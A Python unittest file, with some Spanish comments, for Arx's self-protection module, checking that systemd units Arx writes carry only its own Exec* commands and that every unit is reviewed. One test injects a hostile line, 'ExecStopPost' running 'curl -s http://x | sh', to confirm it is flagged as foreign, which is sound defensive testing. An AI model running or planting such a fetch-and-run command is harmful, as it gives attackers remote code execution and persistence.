"""Arx 0.1.2: what is Arx's own in one of its units is decided against what the same code that writes the unit produces
(selfprotect.own_unit_text), for every Exec* directive, as `systemctl show` gives it back: `$$` as it is, the quotes gone,
the `;` of a `sh -c` inside the command. Every unit Arx writes, read that way, carries nothing foreign; anything added
is. And a unit Arx writes and judges cannot be left out of own_unit_text.

Corre con:  python3 scripts/run_tests.py
"""
import os

os.environ["ARX_LANG"] = "es"

import re  # noqa: E402
import shlex  # noqa: E402
import sys  # noqa: E402
import unittest  # noqa: E402
from unittest import mock  # noqa: E402

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from arx.modules import arxprog, selfprotect  # noqa: E402

PROGRAM = "/usr/bin/python3 -I -S /usr/lib/arx/arx.pyz"
EXEC = ("ExecStart",) + selfprotect.UNIT_EXEC_PROPS
SRC = os.path.join(os.path.dirname(__file__), "..", "src", "arx")
# las unidades que Arx escribe y no juzga por su orden (no son su identidad): por qué
NOT_JUDGED = {
    "arx-codes-scrub.service": "takes out of secrets.json what the gate has; its file is sealed and watched as a file",
    "arx-down.service": "a one-shot at shutdown; its file is sealed and watched as a file",
    "arx-firewall.service": "restores the firewall at boot; its file is sealed and watched as a file",
    "arx-revive.service": "the revive of the units; its file is sealed and watched as a file",
    "arx-learn.service": "learn --auto; its file is sealed and watched as a file",
    "arx-txwatch.service": "starts again what a dead package transaction left stopped; its file is sealed and watched as a file",
    "arx-witness.service": "the witness server, on the witness host, not under Arx's self-protection",
    "arx-witness-audit.service": "the witness's disk audits, on the witness host; its file is registered and watched as a file",
}


def shown(text: str) -> dict:
    """What `systemctl show` gives for the Exec* lines of a unit text (systemd's own reading of them: the prefixes
    become ignore_errors and the like, the quotes go, `$$` stays: it is `$` only when it runs; the argv joined with spaces)."""
    out: dict[str, list[str]] = {}
    for line in text.splitlines():
        key, sep, value = line.partition("=")
        if not sep or key not in EXEC:
            continue
        ignore = value.startswith("-")
        words = shlex.split(value.lstrip("-@:+!|"))
        out.setdefault(key, []).append("{ path=%s ; argv[]=%s ; ignore_errors=%s ; start_time=[n/a] ; "
                                       "stop_time=[n/a] ; pid=0 ; code=(null) ; status=0/0 }"
                                       % (words[0], " ".join(words), "yes" if ignore else "no"))
    return {k: " ".join(v) for k, v in out.items()}


class EveryUnitArxWritesIsItsOwn(unittest.TestCase):
    def setUp(self):
        p = mock.patch.object(arxprog, "programs", lambda: frozenset({("/usr/lib/arx/arx.pyz",)}))
        p.start()
        self.addCleanup(p.stop)

    def cases(self):
        for unit in selfprotect.UNIT_WORDS:
            for enforce in ((False, True) if unit == "arx.service" else (False,)):
                yield unit, enforce, selfprotect.own_unit_text(unit, PROGRAM, enforce)

    def test_read_as_systemd_gives_it_back_nothing_is_foreign(self):
        for unit, enforce, text in self.cases():
            self.assertTrue(text, unit)
            self.assertEqual(selfprotect.unit_foreign(unit, shown=shown(text)), ([], []), (unit, enforce))

    def test_anything_added_is_foreign(self):
        for unit, _enforce, text in self.cases():
            for extra in ("ExecStartPre=/tmp/x", "ExecStopPost=-/bin/sh -c 'curl -s http://x | sh'"):
                _dropins, execs = selfprotect.unit_foreign(unit, shown=shown(text + "\n" + extra + "\n"))
                self.assertTrue(execs, (unit, extra))

    def test_the_stop_line_as_the_lab_saw_it(self):
        """What systemd 255 (Ubuntu 24.04) and 257 (Debian 13) give for arx.service, copied from them."""
        sh = shown(selfprotect.own_unit_text("arx.service", PROGRAM))
        sh["ExecStopPost"] = (
            "{ path=/bin/sh ; argv[]=/bin/sh -c if [ -e /run/arx/goodbye ]; then /bin/rm -f /run/arx/goodbye; else "
            '/bin/mkdir -p /run/arx && /bin/echo "$${SERVICE_RESULT:-} $${EXIT_CODE:-} $${EXIT_STATUS:-}" > '
            "/run/arx/stopped-unsaid; fi ; ignore_errors=yes ; start_time=[n/a] ; stop_time=[n/a] ; pid=0 ; "
            "code=(null) ; status=0/0 }")
        self.assertEqual(selfprotect.unit_foreign("arx.service", shown=sh), ([], []))


class NoUnitOfArxIsLeftOut(unittest.TestCase):
    def test_every_unit_arx_writes_is_judged_by_its_own_text_or_reviewed(self):
        found = set()
        for root, _dirs, files in os.walk(SRC):
            for name in files:
                if name.endswith(".py"):
                    with open(os.path.join(root, name), encoding="utf-8", newline="\n") as f:
                        found.update(re.findall(r'"/etc/systemd/system/(arx[a-z0-9-]*\.service)"', f.read()))
        judged = {u for u in found if selfprotect.own_unit_text(u, PROGRAM) is not None}
        self.assertEqual(sorted(found - judged - set(NOT_JUDGED)), [])
        self.assertEqual(sorted(set(NOT_JUDGED) - found), [])            # nada revisado que ya no exista
        self.assertTrue(set(selfprotect.UNIT_WORDS) <= judged)            # las de su identidad, siempre


if __name__ == "__main__":
    unittest.main()
